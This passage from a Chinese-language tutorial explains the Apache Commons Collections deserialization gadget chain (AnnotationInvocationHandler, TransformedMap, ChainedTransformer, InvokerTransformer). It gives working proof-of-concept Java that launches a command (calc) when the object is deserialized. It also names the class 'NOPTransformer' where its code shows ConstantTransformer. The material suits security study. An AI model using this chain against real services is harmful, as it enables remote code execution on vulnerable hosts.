Target的作用是标注注解的使用范围，这里就不额外介绍了。Target带有一个value属性，我们将Override改写为Target，不过还没有结束；memberType来自memberTypes.get(name)，name是Entry的Key，我们传入的Key是字符串`"Key"`，但memberTypes，也就是Target的成员属性名为`"value"`，所以第一个if仍然不通过

> ![](img/34.png)

需要将插入的Entry的Key更改为字符串`"value"`才行

> ![](img/35.png)

其实这里第二个if也满足了，目前memberType的类型为Class，但value的类型为String，一定会返回false，从而执行memberValue.setValue()

> ![](img/36.png)

> ![](img/37.png)

从执行结果也能看出transform()成功被调用了，抛出异常是因为在AnnotationTypeMismatchExceptionProxy类中不存在getDeclaredMethod方法。下一步就是更改setValue()的参数为我们想要的参数

在Transform的实现类中，存在一个特殊的实现类NOPTransformer，不管接收什么输入，只返回构造器传入的值

```java
public ConstantTransformer(Object constantToReturn) {
    super();
    iConstant = constantToReturn;
}

public Object transform(Object input) {
    return iConstant;
}
```

Transform还有一个实现类ChainedTransformer，它的transform方法可以将多个transformer链式调用，前一个transform的返回值就是后一个transform的参数

```java
public Object transform(Object object) {
    for (int i = 0; i < iTransformers.length; i++) {
        object = iTransformers[i].transform(object);
    }
    return object;
}
```

配合这两个特殊的Transform，就可以绕过AnnotationTypeMismatchExceptionProxy的限制，构建一个ConstantTransformer，传入Runtime.class，然后插入为ChainedTransformer的第一个Transform，后续的Transform分别是getRuntime、invoke以及exec

```java
Map<Object, Object> map = new HashMap<>();
map.put("value", "value");
Map transformedMap = TransformedMap.decorate(map, null, new ChainedTransformer(new Transformer[]{
        new ConstantTransformer(Runtime.class),
        new InvokerTransformer("getDeclaredMethod", new Class[]{String.class, Class[].class}, new Object[]{"getRuntime", null}),
        new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, null}),
        new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc"})
}));
Class<?> aClass = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
Constructor<?> declaredConstructor = aClass.getDeclaredConstructor(Class.class, Map.class);
declaredConstructor.setAccessible(true);
Object o = declaredConstructor.newInstance(Target.class, transformedMap);
serialize(o, "o.ser");
deserialize("o.ser");
```

来梳理一下调用链。反序列化后，首先调用AnnotationInvocationHandler的readObject()，一路执行到memberValue.setValue()，传入的参数是new AnnotationTypeMismatchExceptionProxy()

在AbstractInputCheckedMapDecorator$MapEntry中执行setValue(new AnnotationTypeMismatchExceptionProxy())，又调用了TransformedMap#checkSetValue(new AnnotationTypeMismatchExceptionProxy())

然后调用TransformedMap.valueTransformer#transform(new AnnotationTypeMismatchExceptionProxy())，也就是执行ChainedTransformer的第一个Transformer的transform方法

new ConstantTransformer(Runtime.class).tranform(new AnnotationTypeMismatchExceptionProxy())返回Runtime.class，于是Runtime.class作为参数传入第二个Transformer的transform方法，执行new InvokerTransformer("getDeclaredMethod", new Class[]{String.class, Class[].class}, new Object[]{"getRuntime", null}).transform(Runtime.class)

方法返回一个Method，具体的方法签名是Runtime#getRuntime，再作为参数传入第三个Transform。new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, null}).tranform(Runtime#getRuntime)返回Runtime实例，并作为参数传给第四个Transformer。new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc"}).tranform(Runtime)执行Runtime#exec("calc")，最终调起系统计算器

> ![](img/38.png)
